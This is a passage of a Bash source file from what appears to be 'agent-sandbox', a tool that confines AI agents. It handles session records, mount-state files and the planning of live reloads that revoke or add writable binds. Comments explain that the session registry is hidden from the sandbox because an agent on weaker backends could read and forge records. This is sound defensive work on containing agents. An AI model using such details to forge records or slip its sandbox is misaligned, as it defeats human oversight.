    _i="$(od -An -N4 -tx1 /dev/urandom 2>/dev/null | tr -d ' \n')"
    if [[ ! "$_i" =~ ^[0-9a-f]{8}$ ]]; then
        _i="$(printf '%08x' $(( ((RANDOM << 16) | RANDOM) & 0xffffffff )))"
    fi
    printf '%s' "$_i"
}

# _sess_slurp FILE — read a record file into the array _SESS_LINES. The
# registry can sit on a network file system, where a file another host
# replaces or removes fails mid-read (ESTALE, #108). A `read` loop cannot
# tell that from end of file, so read with `cat`, which reports it; retry
# once. Returns 2 if the file could not be read.
_sess_slurp() {
    local _c
    _c="$(cat -- "$1" 2>/dev/null)" || _c="$(cat -- "$1" 2>/dev/null)" || return 2
    mapfile -t _SESS_LINES <<< "$_c"
}

# _sess_set KEY=VALUE... — merge into $_SESS_DIR/session (atomic).
_sess_set() {
    [[ -n "${_SESS_DIR:-}" && -d "$_SESS_DIR" ]] || return 1
    local -A _kv=()
    local _line _a _k _v _tmp="$_SESS_DIR/.session.$$"
    local -a _SESS_LINES=()
    if [[ -f "$_SESS_DIR/session" ]]; then
        # Never rewrite a record from a partial read.
        _sess_slurp "$_SESS_DIR/session" || return 1
        for _line in "${_SESS_LINES[@]}"; do
            [[ "$_line" == *=* ]] || continue
            _kv["${_line%%=*}"]="${_line#*=}"
        done
    fi
    for _a in "$@"; do
        _k="${_a%%=*}"; _v="${_a#*=}"
        [[ "$_k" =~ ^[a-z_]+$ && "$_v" != *$'\n'* ]] || return 1
        _kv["$_k"]="$_v"
    done
    for _k in "${!_kv[@]}"; do
        printf '%s=%s\n' "$_k" "${_kv[$_k]}"
    done | sort > "$_tmp" || return 1
    mv -f -- "$_tmp" "$_SESS_DIR/session"
}

# _sess_reload_busy — true while a live `reload` of this session is
# applying changes: its marker names the reloader (pid, start time) and is
# ignored once that process is gone.
_sess_reload_busy() {
    local _p _s
    [[ -n "${_SESS_DIR:-}" && -f "$_SESS_DIR/reloading" && ! -L "$_SESS_DIR/reloading" ]] || return 1
    read -r _p _s < "$_SESS_DIR/reloading" 2>/dev/null || return 1
    [[ "$_p" =~ ^[0-9]+$ && "$_s" =~ ^[0-9]+$ ]] || return 1
    [[ "$(_proc_starttime "$_p" 2>/dev/null)" == "$_s" ]]
}

# _sess_publish NAME CONTENT — atomic one-line file in the session dir.
_sess_publish() {
    [[ -n "${_SESS_DIR:-}" && -d "$_SESS_DIR" ]] || return 0
    printf '%s\n' "$2" > "$_SESS_DIR/.$1.$$" 2>/dev/null \
        && mv -f -- "$_SESS_DIR/.$1.$$" "$_SESS_DIR/$1" 2>/dev/null
    return 0
}

# ── State files (the mount guard's expectation arrays) ───────────
# One line per expectation, fields joined by 0x1f (not IFS-whitespace, so
# empty fields survive `read`): kind path policy how ftype uid origin.

_mg_dump_state() {
    local _f="$1" _i _tmp="$1.tmp.$$"
    {
        for _i in "${!_MG_PATH[@]}"; do
            [[ "${_MG_PATH[_i]}" == *$'\n'* || "${_MG_PATH[_i]}" == *"$_SESS_US"* ]] && continue
            printf '%s\x1f%s\x1f%s\x1f%s\x1f%s\x1f%s\x1f%s\n' \
                "${_MG_KIND[_i]}" "${_MG_PATH[_i]}" "${_MG_POLICY[_i]:-0}" \
                "${_MG_HOW[_i]:-}" "${_MG_FTYPE[_i]:-}" "${_MG_UID[_i]:-}" \
                "${_MG_ORIGIN[_i]:-launch}"
        done
    } > "$_tmp" 2>/dev/null || return 1
    mv -f -- "$_tmp" "$_f"
}

# _mg_load_state FILE [guard] — fill the _MG_* arrays from a state file.
# With "guard", apply the repairability rules of MOUNT_GUARD_REBIND the
# way _mount_guard_prepare does (the file is written with rebinding
# enabled, so a reload can decide what is applicable regardless).
_mg_load_state() {
    local _f="$1" _mode="${2:-}" _k _p _pol _how _ft _uid _org _i _j
    _MG_KIND=(); _MG_PATH=(); _MG_ESC=(); _MG_POLICY=(); _MG_HOW=()
    _MG_FTYPE=(); _MG_UID=(); _MG_ORIGIN=()
    [[ -r "$_f" && ! -L "$_f" ]] || return 1
    while IFS=$'\x1f' read -r _k _p _pol _how _ft _uid _org || [[ -n "$_k" ]]; do
        case "$_k" in rw|ro|mask) ;; *) continue ;; esac
        [[ "$_p" == /?* ]] || continue
        [[ "$_pol" == 1 ]] || _pol=0
        case "$_how" in null|tmpfs|ro|rw) ;; *) _how="" ;; esac
        case "$_ft" in f|d) ;; *) _ft="" ;; esac
        [[ "$_uid" =~ ^[0-9]+$ ]] || _uid=""
        [[ "$_org" =~ ^[a-z]+$ ]] || _org="launch"
        _MG_KIND+=("$_k"); _MG_PATH+=("$_p"); _MG_ESC+=("$(_mg_esc "$_p")")
        _MG_POLICY+=("$_pol"); _MG_HOW+=("$_how"); _MG_FTYPE+=("$_ft")
        _MG_UID+=("$_uid"); _MG_ORIGIN+=("$_org")
    done < "$_f"
    if [[ "$_mode" == guard && "${MOUNT_GUARD_REBIND:-true}" != true ]]; then
        for _i in "${!_MG_PATH[@]}"; do
            [[ -n "${_MG_HOW[_i]}" ]] || continue
            if [[ "${_MG_HOW[_i]}" == rw ]]; then _MG_HOW[_i]=""; continue; fi
            for _j in "${!_MG_PATH[@]}"; do
                if [[ "${_MG_PATH[_j]}" == "${_MG_PATH[_i]}"/* ]]; then _MG_HOW[_i]=""; break; fi
            done
        done
    fi
    return 0
}

# _rl_state_set KIND PATH POLICY HOW FTYPE UID ORIGIN — replace or add.
_rl_state_set() {
    local _i
    for _i in "${!_MG_PATH[@]}"; do
        if [[ "${_MG_PATH[_i]}" == "$2" ]]; then
            _MG_KIND[_i]="$1"; _MG_POLICY[_i]="$3"; _MG_HOW[_i]="$4"
            _MG_FTYPE[_i]="$5"; _MG_UID[_i]="$6"; _MG_ORIGIN[_i]="$7"
            return 0
        fi
    done
    _MG_KIND+=("$1"); _MG_PATH+=("$2"); _MG_ESC+=("$(_mg_esc "$2")")
    _MG_POLICY+=("$3"); _MG_HOW+=("$4"); _MG_FTYPE+=("$5"); _MG_UID+=("$6")
    _MG_ORIGIN+=("$7")
    return 0
}

# Per-launch helper dirs (chaperon FIFO, proxy sockets, mail-block
# stubs) get a new random name on every launch; they are not policy.
_reload_volatile() {
    case "${1##*/}" in
        chaperon-*|agent-sandbox-proxy-*|agent-sandbox-mailblock-*) return 0 ;;
    esac
    return 1
}

# _sess_dump_launch_config FILE — the config that no mount reflects and
# no running process can pick up: reload reports a change as "restart".
_sess_dump_launch_config() {
    local _f="$1" _tmp="$1.tmp.$$" _n
    {
        for _n in _SANDBOX_CHILD_ENV _SANDBOX_ENV_PATH HOME_ACCESS PRIVATE_TMP \
                  PRIVATE_IPC FILTER_PASSWD NETWORK_FILTER_MODE NETWORK_FILTER_FALLBACK \
                  NETWORK_MAIL_BLOCK NETWORK_BLOCKLIST NETWORK_BLOCKLIST_EXCEPT \
                  SANDBOX_NPROC_LIMIT DEVICES DEVICES_BLACKLIST BLOCKED_ENV_VARS \
                  BLOCKED_ENV_PATTERNS ALLOWED_ENV_VARS HIDE_FROM_SANDBOX \
                  ENABLED_AGENTS HOME_SEEDED_FILES SANDBOX_MODULES \
                  ALLOW_NESTED_SANDBOX; do
            # Attribute flags (exported or not) are not configuration:
            # compare the values only.
            printf '%s\x1f%s\n' "$_n" "$(declare -p "$_n" 2>/dev/null | tr '\n' ' ' \
                | sed -E 's/^declare -[-a-zA-Z]+ /declare -- /')"
        done
    } > "$_tmp" 2>/dev/null || return 1
    mv -f -- "$_tmp" "$_f"
}

# _sess_write_view STATE OUT [LOG_LEVEL] — the chaperon's reloadable view:
# every path the session has writable, from the applied mount state.
_sess_write_view() {
    local _s="$1" _o="$2" _lvl="${3:-info}" _k _p _r
    {
        printf 'log_level\t%s\n' "$_lvl"
        while IFS=$'\x1f' read -r _k _p _r; do
            if [[ "$_k" == rw ]] && ! _reload_volatile "$_p"; then
                printf 'writable\t%s\n' "$_p"
            fi
        done < "$_s"
    } > "$_o.tmp.$$" 2>/dev/null || return 1
    mv -f -- "$_o.tmp.$$" "$_o"
}

# _sess_plan_dump PROJECT OUTDIR — (plan mode) write the desired state
# of a launch for PROJECT into OUTDIR. Run after backend_prepare.
_sess_plan_dump() {
    (
        MOUNT_GUARD_REBIND=true
        _mount_guard_prepare "$1" || exit 3
        _mg_dump_state "$2/state.tsv" || exit 1
        _sess_dump_launch_config "$2/launch-config" || exit 1
        _sess_write_view "$2/state.tsv" "$2/chaperon-view" "${CHAPERON_LOG_LEVEL:-info}" || exit 1
    )
}

# _sess_register PROJECT CHAPERON_DIR — record this launch. Run after
# backend_prepare (and after the dry-run exit). Failure is not fatal.
_sess_register() {
    local _proj="$1" _chap="${2:-}" _id _dir _st
    [[ -n "${_SESS_BASE:-}" ]] || return 1
    # Only bwrap sessions can be reloaded, and only bwrap masks the
    # registry inside the sandbox: on landlock or firejail an agent with a
    # writable HOME could read and forge records.
    [[ "${SANDBOX_BACKEND:-}" == bwrap ]] || return 1
    _sess_mkbase "$_SESS_BASE" || return 1
    _sess_prune "$_SESS_BASE"
    _id="$(_sess_new_id)"; _dir="$_SESS_BASE/$_id"
    ( umask 077; mkdir -- "$_dir" ) 2>/dev/null || return 1
    _SESS_DIR="$_dir"; _SESS_ID="$_id"
    _st="$(_proc_starttime "$$")" || { rm -rf -- "$_dir"; _SESS_DIR=""; return 1; }
    if [[ "$_proj" == *$'\n'* || "$_chap" == *$'\n'* ]]; then
        rm -rf -- "$_dir"; _SESS_DIR=""; return 1
    fi
    _sess_set "id=$_id" "version=$(_sess_version)" "backend=${SANDBOX_BACKEND:-}" \
        "project=$_proj" "launcher_pid=$$" "launcher_start=$_st" \
        "started=$(date +%s)" "host=$(_sess_host)" "conf=${SANDBOX_CONF:-}" \
        "home_access_env=${_HOME_ACCESS_ENV:-}" "chaperon_dir=$_chap" \
        || { rm -rf -- "$_dir"; _SESS_DIR=""; return 1; }
    if [[ "${SANDBOX_BACKEND:-}" == bwrap ]]; then
        ( MOUNT_GUARD_REBIND=true
          _mount_guard_prepare "$_proj" || exit 0
          _mg_dump_state "$_dir/state.tsv"
          _sess_write_view "$_dir/state.tsv" "$_dir/chaperon-view" "${CHAPERON_LOG_LEVEL:-info}" ) || true
    fi
    _sess_dump_launch_config "$_dir/launch-config" || true
    return 0
}

# _sess_rm_dir DIR — remove one session directory (shape-checked).
_sess_rm_dir() {
    local _d="$1" _pp
    _pp="${_d%/*}"
    [[ "${_d##*/}" =~ ^[0-9a-f]{8}$ && "${_pp##*/}" == sessions \
       && -d "$_d" && ! -L "$_d" && -O "$_d" ]] || return 1
    rm -rf -- "$_d" 2>/dev/null
    return 0
}

_sess_remove() {
    if [[ -n "${_SESS_DIR:-}" ]]; then _sess_rm_dir "$_SESS_DIR" || true; fi
    return 0
}

# _sess_guard_exit LAUNCHER_PID — the guard has ended; if the launcher is
# gone too, the session is over.
_sess_guard_exit() {
    if [[ -z "$(_proc_starttime "$1" 2>/dev/null)" ]]; then _sess_remove; fi
    return 0
}

# _sess_read DIR — parse and validate one record into _SESS.
# 0 valid; 1 invalid; 2 the file could not be read (state unknown).
_sess_read() {
    local _d="$1" _line _k _v _id="${1##*/}"
    local -a _SESS_LINES=()
    _SESS=()
    [[ "$_id" =~ ^[0-9a-f]{8}$ && -d "$_d" && ! -L "$_d" && -O "$_d" \
       && -f "$_d/session" && ! -L "$_d/session" ]] || return 1
    _sess_slurp "$_d/session" || return 2
    for _line in "${_SESS_LINES[@]}"; do
        [[ "$_line" == *=* ]] || continue
        _k="${_line%%=*}"; _v="${_line#*=}"
        [[ "$_k" =~ ^[a-z_]+$ ]] || continue
        _SESS["$_k"]="$_v"
    done
    [[ "${_SESS[id]:-}" == "$_id" ]] || return 1
    [[ "${_SESS[launcher_pid]:-}" =~ ^[0-9]+$ && "${_SESS[launcher_start]:-}" =~ ^[0-9]+$ \
       && "${_SESS[started]:-}" =~ ^[0-9]+$ ]] || return 1
    [[ "${_SESS[project]:-}" == /?* && "${_SESS[project]}" != *[[:cntrl:]]* ]] || return 1
    [[ "${_SESS[backend]:-}" =~ ^[a-z]+$ ]] || return 1
    [[ "${_SESS[version]:-}" =~ ^[A-Za-z0-9._+-]+$ ]] || return 1
    [[ "${_SESS[host]:-}" != *[[:cntrl:]]* ]] || return 1
    for _k in chaperon_pid chaperon_start; do
        [[ -z "${_SESS[$_k]:-}" || "${_SESS[$_k]}" =~ ^[0-9]+$ ]] || return 1
    done
    [[ -z "${_SESS[chaperon_dir]:-}" || "${_SESS[chaperon_dir]}" == /?* ]] || return 1
    [[ -z "${_SESS[conf]:-}" || "${_SESS[conf]}" == /?* ]] || return 1
    [[ "${_SESS[conf]:-}" != *[[:cntrl:]]* ]] || return 1
    case "${_SESS[home_access_env]:-}" in ""|restricted|tmpwrite|read|write) ;; *) return 1 ;; esac
    [[ "${_SESS[chaperon_dir]:-}" != *[[:cntrl:]]* ]] || return 1
    _SESS[dir]="$_d"
    return 0
}

# _sess_alive — is the record in _SESS a live session of this host?
# 0 live; 1 dead (prune it); 2 another host (leave it); 3 the sandbox's
# mount namespace changed (ignore it; the owner cleans up).
_sess_alive() {
    local _st _np="" _ni="" _nst="" _cur
    [[ "${_SESS[host]:-}" == "$(_sess_host)" ]] || return 2
    _st="$(_proc_starttime "${_SESS[launcher_pid]}" 2>/dev/null)" || return 1
    [[ "$_st" == "${_SESS[launcher_start]}" ]] || return 1
    [[ "$(stat -c %u "/proc/${_SESS[launcher_pid]}" 2>/dev/null)" == "$(id -u)" ]] || return 1
    if [[ -f "${_SESS[dir]}/ns" && ! -L "${_SESS[dir]}/ns" ]]; then
        read -r _np _ni _nst < "${_SESS[dir]}/ns" 2>/dev/null || true
        if [[ "$_np" =~ ^[0-9]+$ && "$_ni" =~ ^[0-9]+$ ]]; then
            _cur="$(stat -L -c %i "/proc/$_np/ns/mnt" 2>/dev/null)" || return 3
            [[ "$_cur" == "$_ni" ]] || return 3
        fi
    fi
    return 0
}

# _sess_prune_invalid DIR — an unreadable record is removed once it is
# older than ten minutes (a launch writes it within milliseconds).
_sess_prune_invalid() {
    local _d="$1"
    [[ "${_d##*/}" =~ ^[0-9a-f]{8}$ && -d "$_d" && ! -L "$_d" && -O "$_d" ]] || return 0
    if [[ -n "$(find "$_d" -maxdepth 0 -mmin +10 2>/dev/null)" ]]; then
        # Deleting a live session's record is not undoable: look again, in
        # case the first failure was transient (a stale handle on stat).
        local _rc=0
        _sess_read "$_d" || _rc=$?
        [[ $_rc -ne 1 ]] || _sess_rm_dir "$_d" || true
    fi
    return 0
}

# _sess_prune BASE — drop the records of dead sessions of this host.
_sess_prune() {
    _sess_live_ids "$1" >/dev/null
    return 0
}

# Another host's session cannot be probed. Its chaperon touches the record
# directory hourly (chaperon.sh, _chaperon_heartbeat); one that has not been
# touched for 30 days belongs to a session that ended without cleaning up
# (a killed job, a rebooted node) and is removed.
_SESS_STALE_MIN=43200

# _sess_live_ids BASE — print the ids of live sessions, oldest first;
# dead and invalid records are pruned on the way. A record that cannot be
# read may belong to a running session, so it is skipped and kept.
_sess_live_ids() {
    local _b="$1" _d _rc
    local -a _rows=() _foreign=()
    [[ -d "$_b" && ! -L "$_b" && -O "$_b" ]] || return 0
    for _d in "$_b"/*; do
        [[ -d "$_d" ]] || continue
        _rc=0; _sess_read "$_d" || _rc=$?
        if [[ $_rc -eq 2 ]]; then
            echo "sandbox: note — could not read session record '$_d'; leaving it" >&2
            continue
        elif [[ $_rc -ne 0 ]]; then
            _sess_prune_invalid "$_d"
            continue
        fi
        _rc=0; _sess_alive || _rc=$?
        if [[ $_rc -eq 0 ]]; then
            _rows+=("${_SESS[started]} ${_SESS[id]}")
        elif [[ $_rc -eq 1 ]]; then
            _sess_rm_dir "$_d" || true
        elif [[ $_rc -eq 2 ]]; then
            _foreign+=("$_d")
        fi
    done
    # One find for all of them: the registry can sit on NFS, where a fork
    # per record is what made launches slow (#104).
    if (( ${#_foreign[@]} > 0 )); then
        local -A _stale=()
        while IFS= read -r -d '' _d; do
            _stale["${_d##*/}"]=1
        done < <(find "$_b" -mindepth 1 -maxdepth 1 -type d -mmin "+$_SESS_STALE_MIN" -print0 2>/dev/null)
        for _d in "${_foreign[@]}"; do
            [[ -z "${_stale[${_d##*/}]:-}" ]] || _sess_rm_dir "$_d" || true
        done
    fi
    if (( ${#_rows[@]} > 0 )); then
        printf '%s\n' "${_rows[@]}" | sort -n -s -k1,1 | cut -d' ' -f2
    fi
    return 0
}

# _sess_ppid PID — parent pid.
_sess_ppid() {
    local _pid="$1" _s
    _s="$(cat "/proc/$_pid/stat" 2>/dev/null)" || return 1
    _s="${_s##*) }"
    # shellcheck disable=SC2086  # intentional split of stat fields
    set -- $_s
    printf '%s' "${2:-}"
}

# _sess_descends PID ANCESTOR — ANCESTOR is within six parents of PID.
_sess_descends() {
    local _p="$1" _a="$2" _n=0
    while [[ "$_p" =~ ^[0-9]+$ && "$_p" -gt 1 && $_n -lt 6 ]]; do
        _p="$(_sess_ppid "$_p")" || return 1
        [[ "$_p" == "$_a" ]] && return 0
        _n=$((_n + 1))
    done
    return 1
}

# _sess_signal_verified PID START LAUNCHER SIG — signal a host process of
# the session, after checking it is the one recorded.
_sess_signal_verified() {
    local _pid="$1" _start="$2" _l="$3" _sig="$4"
    [[ "$_pid" =~ ^[0-9]+$ && "$_start" =~ ^[0-9]+$ ]] || return 1
    [[ "$(_proc_starttime "$_pid" 2>/dev/null)" == "$_start" ]] || return 1
    [[ "$(stat -c %u "/proc/$_pid" 2>/dev/null)" == "$(id -u)" ]] || return 1
    _sess_descends "$_pid" "$_l" || return 1
    kill "-$_sig" "$_pid" 2>/dev/null
}

# _sess_resolve BASE ID PROJECT — pick the session to act on and leave
# its record in _SESS. 1: none; 2: ambiguous or bad argument.
_sess_resolve() {
    local _b="$1" _want="$2" _wproj="$3" _id _cwd _p _best=0
    local -a _ids=() _exact=() _under=() _cand=()
    mapfile -t _ids < <(_sess_live_ids "$_b")
    if [[ -n "$_want" ]]; then
        if [[ ! "$_want" =~ ^[0-9a-f]{1,8}$ ]]; then
            echo "agent-sandbox: '$_want' is not a session id (see: agent-sandbox sessions)" >&2
            return 2
        fi
        for _id in "${_ids[@]+"${_ids[@]}"}"; do
            if [[ "$_id" == "$_want"* ]]; then _cand+=("$_id"); fi
        done
    else
        if [[ -n "$_wproj" ]]; then
            _cwd="$(cd -- "$_wproj" 2>/dev/null && pwd -P)" || {
                echo "agent-sandbox: no such directory: $_wproj" >&2; return 2; }
        else
            _cwd="$(pwd -P)" || return 2
        fi
        for _id in "${_ids[@]+"${_ids[@]}"}"; do
            _sess_read "$_b/$_id" || continue
            _p="${_SESS[project]}"
            if [[ "$_p" == "$_cwd" ]]; then
                _exact+=("$_id")
            elif [[ -z "$_wproj" && "$_cwd" == "${_p%/}"/* ]]; then
                _under+=("$_id")
                if [[ ${#_p} -gt $_best ]]; then _best=${#_p}; fi
            fi
        done
        if (( ${#_exact[@]} > 0 )); then
            _cand=("${_exact[@]}")
        else
            for _id in "${_under[@]+"${_under[@]}"}"; do
                _sess_read "$_b/$_id" || continue
                if [[ ${#_SESS[project]} -eq $_best ]]; then _cand+=("$_id"); fi
            done
        fi
    fi
    case ${#_cand[@]} in
        0)
            if [[ -n "$_want" ]]; then
                echo "agent-sandbox: no live session with id '$_want' (see: agent-sandbox sessions)" >&2
            else
                echo "agent-sandbox: no live session for ${_wproj:-this directory} (see: agent-sandbox sessions)" >&2
            fi
            return 1 ;;
        1) ;;
        *)
            echo "agent-sandbox: ambiguous: ${#_cand[@]} live sessions match; name one:" >&2
            for _id in "${_cand[@]}"; do
                _sess_read "$_b/$_id" && echo "  $_id  ${_SESS[project]}" >&2
            done
            return 2 ;;
    esac
    _sess_read "$_b/${_cand[0]}" || return 1
    return 0
}

# ── `agent-sandbox sessions` ─────────────────────────────────────

_sess_cli_sessions() {
    local _base _id
    local -a _ids=()
    case "${1:-}" in
        -h|--help)
            cat <<'EOF'
Usage: agent-sandbox sessions

List the live sandbox sessions of this user on this host: id, start time,
version, backend and project directory. Use the id with `agent-sandbox
reload`.
EOF
            return 0 ;;
        "") ;;
        *) echo "Error: unexpected argument '$1' (usage: agent-sandbox sessions)" >&2; return 2 ;;
    esac
    _base="$(_sess_base_dir)"
    mapfile -t _ids < <(_sess_live_ids "$_base")
    if (( ${#_ids[@]} == 0 )); then
        echo "No live sandbox sessions."
        return 0
    fi
    printf '%-9s %-17s %-9s %-8s %s\n' ID STARTED VERSION BACKEND PROJECT
    for _id in "${_ids[@]}"; do
        _sess_read "$_base/$_id" || continue
        printf '%-9s %-17s %-9s %-8s %s\n' "$_id" \
            "$(date -d "@${_SESS[started]}" '+%Y-%m-%d %H:%M' 2>/dev/null || echo "${_SESS[started]}")" \
            "${_SESS[version]}" "${_SESS[backend]}" "${_SESS[project]}"
    done
    return 0
}

# ── Reload: plan ─────────────────────────────────────────────────

# _rl_sort_depth ARRAYNAME — stable sort of paths, parents first.
_rl_sort_depth() {
    local -n _rsd_arr="$1"
    local _x
    local -a _tmp=()
    (( ${#_rsd_arr[@]} > 1 )) || return 0
    for _x in "${_rsd_arr[@]}"; do _tmp+=("$(_mg_depth "$_x") $_x"); done
    mapfile -t _tmp < <(printf '%s\n' "${_tmp[@]}" | sort -n -s -k1,1)
    _rsd_arr=()
    for _x in "${_tmp[@]}"; do _rsd_arr+=("${_x#* }"); done
    return 0
}

# Whether a mount point is currently present in the sandbox: overridden
# by the unit tests; the default reads the table _mg_read_mountinfo made.
_RELOAD_PRESENT_FN="_rl_is_present"
_rl_is_present() { [[ -n "${_MG_TOP_FS[$(_mg_esc "$1")]+x}" ]]; }

# _reload_plan CURRENT_STATE DESIRED_STATE — print the plan, one line per
# action, fields joined by 0x1f:
#   REVOKE path                       remount the writable bind read-only
#   ADD kind path policy how ftype uid   mount (writable binds first)
#   REAPPLY kind path policy how ftype uid   re-create a mount that a new
#                                     bind on a parent would hide
#   NOTE text | REFUSE path reason | RESTART text
# The desired state comes from the launch-time builder, so additions are
# in launch order; a removal is a revocation, never an unmount.
_reload_plan() {
    local _cur="$1" _new="$2" _i _p _q _nk _ck _anc _blocked
    local -A c_kind=() c_how=() c_pol=() c_ft=() c_uid=() c_org=()
    local -A n_kind=() n_how=() n_pol=() n_ft=() n_uid=()
    local -A add_set=() revoke_set=() seen=()
    local -a c_order=() n_order=() adds_rw=() adds_ov=() revokes=() adds=() reapply=()
    local -a lines_note=() lines_restart=() lines_refuse=()

    _mg_load_state "$_cur" || {
        printf 'ERROR\x1fthe session has no readable mount state (started by another version?)\n'; return 1; }
    for _i in "${!_MG_PATH[@]}"; do
        _p="${_MG_PATH[_i]}"
        c_kind["$_p"]="${_MG_KIND[_i]}"; c_how["$_p"]="${_MG_HOW[_i]}"
        c_pol["$_p"]="${_MG_POLICY[_i]}"; c_ft["$_p"]="${_MG_FTYPE[_i]}"
        c_uid["$_p"]="${_MG_UID[_i]}"; c_org["$_p"]="${_MG_ORIGIN[_i]}"
        c_order+=("$_p")
    done
    _mg_load_state "$_new" || {
        printf 'ERROR\x1fcannot read the desired mount state\n'; return 1; }
    for _i in "${!_MG_PATH[@]}"; do
        _p="${_MG_PATH[_i]}"
        n_kind["$_p"]="${_MG_KIND[_i]}"; n_how["$_p"]="${_MG_HOW[_i]}"
        n_pol["$_p"]="${_MG_POLICY[_i]}"; n_ft["$_p"]="${_MG_FTYPE[_i]}"
        n_uid["$_p"]="${_MG_UID[_i]}"
        n_order+=("$_p")
    done

    # Revocations and notes: what the session has that the config no longer asks for.
    for _p in "${c_order[@]}"; do
        _reload_volatile "$_p" && continue
        _ck="${c_kind[$_p]}"; _nk="${n_kind[$_p]:-}"
        case "$_ck" in
            rw)
                [[ "$_nk" == rw ]] && continue
                _anc=""
                if [[ -z "$_nk" ]]; then
                    for _q in "${n_order[@]}"; do
                        if [[ "${n_kind[$_q]}" == rw && "$_p" == "$_q"/* ]] && ! _reload_volatile "$_q"; then
                            _anc="$_q"; break
                        fi
                    done
                fi
                if [[ -n "$_anc" ]]; then
                    lines_note+=("$_p stays writable through $_anc; its own bind is kept")
                else
                    revokes+=("$_p"); revoke_set["$_p"]=1
                fi ;;
            ro|mask)
                if [[ -z "$_nk" && "${c_org[$_p]}" != rev ]]; then
                    lines_note+=("protection at $_p is no longer in the config but stays enforced until the session is restarted")
                fi ;;
        esac
    done

    # Additions, in launch order: writable binds first, then overlays.
    for _p in "${n_order[@]}"; do
        _reload_volatile "$_p" && continue
        _nk="${n_kind[$_p]}"; _ck="${c_kind[$_p]:-}"
        case "$_nk" in
            rw)
                [[ "$_ck" == rw ]] && continue
                if [[ "$_ck" == mask ]]; then
                    lines_restart+=("$_p changed from a mask to a writable bind"); continue
                fi
                adds_rw+=("$_p") ;;
            ro|mask)
                if [[ -z "$_ck" ]]; then
                    adds_ov+=("$_p")
                elif [[ "$_ck" == "$_nk" ]]; then
                    :
                elif [[ "$_ck" == rw && "$_nk" == ro ]]; then
                    :   # revoked above
                else
                    lines_restart+=("$_p changed protection kind ($_ck to $_nk)")
                fi ;;
        esac
    done
    _rl_sort_depth adds_rw
    _rl_sort_depth adds_ov
    adds=("${adds_rw[@]}" "${adds_ov[@]}")
    for _p in "${adds[@]}"; do add_set["$_p"]=1; done

    # A new mount at P hides every mount below P that the session already
    # has. They are re-created on top of it; one that cannot be re-created
    # blocks the addition.
    local -a kept=()
    for _p in "${adds[@]}"; do
        _blocked=""
        if [[ -n "${_RL_PROTECT:-}" && ( "$_RL_PROTECT" == "$_p" || "$_RL_PROTECT" == "$_p"/* ) ]]; then
            lines_refuse+=("$_p${_SESS_US}would expose the session registry that the sandbox hides; restart the session")
            add_set["$_p"]=""
            continue
        fi
        for _q in "${c_order[@]}"; do
            [[ "$_q" == "$_p"/* ]] || continue
            _reload_volatile "$_q" && continue
            "$_RELOAD_PRESENT_FN" "$_q" || continue
            [[ -n "${add_set[$_q]:-}" ]] && continue
            if [[ -n "${revoke_set[$_q]:-}" ]]; then
                [[ -n "${c_ft[$_q]}" ]] || { _blocked="$_q"; break; }
            elif [[ -z "${c_how[$_q]}" ]]; then
                _blocked="$_q"; break
            fi
        done
        if [[ -n "$_blocked" ]]; then
            lines_refuse+=("$_p${_SESS_US}would hide the existing mount at $_blocked, which cannot be re-created live; restart the session")
            add_set["$_p"]=""
        else
            kept+=("$_p")
        fi
    done
    adds=("${kept[@]}")
    for _p in "${adds[@]}"; do
        for _q in "${c_order[@]}"; do
            [[ "$_q" == "$_p"/* ]] || continue
            _reload_volatile "$_q" && continue
            "$_RELOAD_PRESENT_FN" "$_q" || continue
            [[ -n "${add_set[$_q]:-}" || -n "${seen[$_q]:-}" ]] && continue
            seen["$_q"]=1; reapply+=("$_q")
        done
    done
    _rl_sort_depth reapply

    for _p in "${lines_restart[@]}"; do printf 'RESTART\x1f%s\n' "$_p"; done
    for _p in "${lines_refuse[@]}"; do printf 'REFUSE\x1f%s\n' "$_p"; done
    for _p in "${lines_note[@]}"; do printf 'NOTE\x1f%s\n' "$_p"; done
    for _p in "${revokes[@]}"; do printf 'REVOKE\x1f%s\n' "$_p"; done
    for _p in "${adds[@]}"; do
        printf 'ADD\x1f%s\x1f%s\x1f%s\x1f%s\x1f%s\x1f%s\n' "${n_kind[$_p]}" "$_p" \
            "${n_pol[$_p]}" "${n_how[$_p]}" "${n_ft[$_p]}" "${n_uid[$_p]}"
    done
    for _p in "${reapply[@]}"; do
        if [[ -n "${revoke_set[$_p]:-}" ]]; then
            printf 'REAPPLY\x1fro\x1f%s\x1f1\x1fro\x1f%s\x1f%s\n' "$_p" "${c_ft[$_p]}" "${c_uid[$_p]}"
        else
            printf 'REAPPLY\x1f%s\x1f%s\x1f%s\x1f%s\x1f%s\x1f%s\n' "${c_kind[$_p]}" "$_p" \
                "${c_pol[$_p]}" "${c_how[$_p]}" "${c_ft[$_p]}" "${c_uid[$_p]}"
        fi
    done
    return 0
}

# _reload_short VALUE — a value for a message: declare's prefix dropped, cut at 100 characters.
_reload_short() {
    local _v="${1#declare -- }"
    if (( ${#_v} > 100 )); then _v="${_v:0:100}..."; fi
    printf '%s' "$_v"
}

# _reload_env_diff OLD NEW — RESTART lines for launch config that
# changed; none of it can reach processes that are already running.
_reload_env_diff() {
    local -A o=() n=() seen=()
    local _k _v _label
    [[ -r "$1" && -r "$2" ]] || return 0
    while IFS=$'\x1f' read -r _k _v || [[ -n "$_k" ]]; do o["$_k"]="$_v"; done < "$1"
    while IFS=$'\x1f' read -r _k _v || [[ -n "$_k" ]]; do n["$_k"]="$_v"; done < "$2"
    for _k in "${!n[@]}" "${!o[@]}"; do
        [[ -z "${seen[$_k]:-}" ]] || continue
        seen["$_k"]=1
        [[ "${o[$_k]-<none>}" == "${n[$_k]-<none>}" ]] && continue
        case "$_k" in
            _SANDBOX_CHILD_ENV) _label="SANDBOX_ENV" ;;
            _SANDBOX_ENV_PATH) _label="PATH (from SANDBOX_ENV)" ;;
            *) _label="$_k" ;;
        esac
        printf 'RESTART\x1f%s changed (was: %s; now: %s); environment and process-level settings cannot reach a running session\n' \
            "$_label" "$(_reload_short "${o[$_k]-<none>}")" "$(_reload_short "${n[$_k]-<none>}")"
    done
    return 0
}

# _reload_print_plan PLAN — human-readable; sets _RL_NACT (mount actions)
# and _RL_NBAD (items that need a restart or were refused).
_RL_NACT=0; _RL_NBAD=0
_reload_print_plan() {
    local _act _a _b _c _d _e _f
    _RL_NACT=0; _RL_NBAD=0
    while IFS=$'\x1f' read -r _act _a _b _c _d _e _f; do
        case "$_act" in
            REVOKE)  printf '  - revoke write access  %s\n' "$_a"; _RL_NACT=$((_RL_NACT + 1)) ;;
            ADD)
                case "$_a" in
                    rw)   printf '  + writable bind       %s\n' "$_b" ;;
